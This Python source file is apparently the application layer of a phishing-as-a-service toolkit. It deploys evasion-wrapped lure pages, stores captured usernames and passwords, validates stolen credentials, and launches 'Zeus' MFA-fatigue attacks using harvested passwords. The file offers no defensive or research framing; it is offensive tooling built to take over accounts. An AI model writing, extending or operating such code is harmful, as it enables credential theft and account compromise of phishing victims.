"""
Phishing Application Service: Orchestrates phishing campaigns and lures.
"""
import logging
from typing import Dict, Any, List, Optional
from pathlib import Path
from src.domain.phishing.phishing_domain import CerberusValidator, HydraEngine, ZeusEngine
from src.domain.phishing.instrumentation import LureInstrumenter

class PhishingService:
    """
    Application Service to orchestrate phishing operations.
    Follows DDD principles by delegating domain logic to domain services.
    """
    
    def __init__(self, cerberus: CerberusValidator, hydra: HydraEngine, zeus: ZeusEngine, instrumenter: LureInstrumenter):
        self.cerberus = cerberus
        self.hydra = hydra
        self.zeus = zeus
        self.instrumenter = instrumenter
        self.active_lures: List[Dict[str, str]] = []
        self.captured_credentials: List[Dict[str, Any]] = []

    def deploy_custom_lure(self, html: str, bypass_instance: Any) -> str:
        """
        Orchestrates the instrumentation and deployment of a custom lure.
        
        Args:
            html: Raw HTML content.
            bypass_instance: Instance of BypassService to apply structural evasion.
            
        Returns:
            The URL of the deployed lure.
        """
        logging.info("[*] 🚀 PhishingService: Deploying custom lure...")
        
        # 1. Standard Instrumentation (Domain Layer)
        instrumented = self.instrumenter.instrument(html)
        
        # 2. Bypass Instrumentation (Orchestrated)
        # Note: We pass bypass_instance from hub to avoid circular dependencies
        from src.application.hub import hub # Local import if needed
        use_phantom = hub.config.get("ghost_dom_enabled", False)
        use_titan = hub.config.get("titan_mode_enabled", False)
        
        final_html = bypass_instance.instrument_lure(
            instrumented,
            use_phantom=use_phantom,
            use_titan=use_titan,
            use_randomization=use_phantom or use_titan
        )
        
        # 3. OVERLORD PhaaS Instrumentation (Application Layer)
        final_html = hub.overlord.instrument_phaas_lure(final_html, hub.config.all)
        
        # 4. PROJECT APEX: Cognitive Warfare (Application Layer)
        final_html = hub.apex.apply_apex_tactics(final_html, hub.config.all)
        
        # 5. Persistence (Infrastructure concern handled in Application Layer)
        base_path = Path(__file__).parent.parent.parent
        for folder in ['public', 'dist']:
            target = base_path / 'src' / 'web' / 'client' / folder / 'custom_lure.html'
            if target.parent.exists():
                with open(target, 'w', encoding='utf-8') as f:
                    f.write(final_html)
                    
        return "/custom_lure.html"

    def capture_credential(self, username: str, password: str, source: str = "UNKNOWN") -> None:
        """Stores a captured credential."""
        from datetime import datetime
        self.captured_credentials.append({
            "username": username,
            "password": password,
            "source": source,
            "captured_at": datetime.now().isoformat()
        })
        logging.info(f"[+] 💰 PhishingService: Captured creds for {username} from {source}")

    def get_captured_credentials(self) -> List[Dict[str, Any]]:
        """Retrieves all captured credentials."""
        return self.captured_credentials

    def validate_creds(self, username: str, password: str) -> Dict[str, str]:
        """Validates credentials via Cerberus domain service."""
        logging.info(f"[*] PhishingService: Requesting validation for {username}")
        return self.cerberus.validate(username, password)

    def start_zeus_attack(self, target: str, type: str) -> bool:
        """Launches a Zeus MFA fatigue attack."""
        attack_id = target # Use target as ID for easy frontend lookup
        
        # We need a password for Zeus to "fatigue" the login
        # Usually we use the most recently captured password for this target
        password = "PASSWORD_STUB"
        for cred in reversed(self.captured_credentials):
            if cred["username"] == target:
                password = cred["password"]
                break
                
        logging.info(f"[*] PhishingService: Launching Zeus attack on {target}")
        return self.zeus.start_attack(attack_id, target, password, type)

    def stop_zeus_attack(self, target: str) -> bool:
        """Stops a running Zeus attack."""
        logging.info(f"[*] PhishingService: Stopping Zeus attack on {target}")
        return self.zeus.stop_attack(target)

    def get_campaign_status(self) -> Dict[str, Any]:
        """Provides a unified view of all phishing activities."""
        return {
            "zeus_attacks": self.zeus.get_status(),
            "hydra_health": self.hydra.check_health(),
            "active_lures_count": len(self.active_lures),
            "total_captured": len(self.captured_credentials)
        }
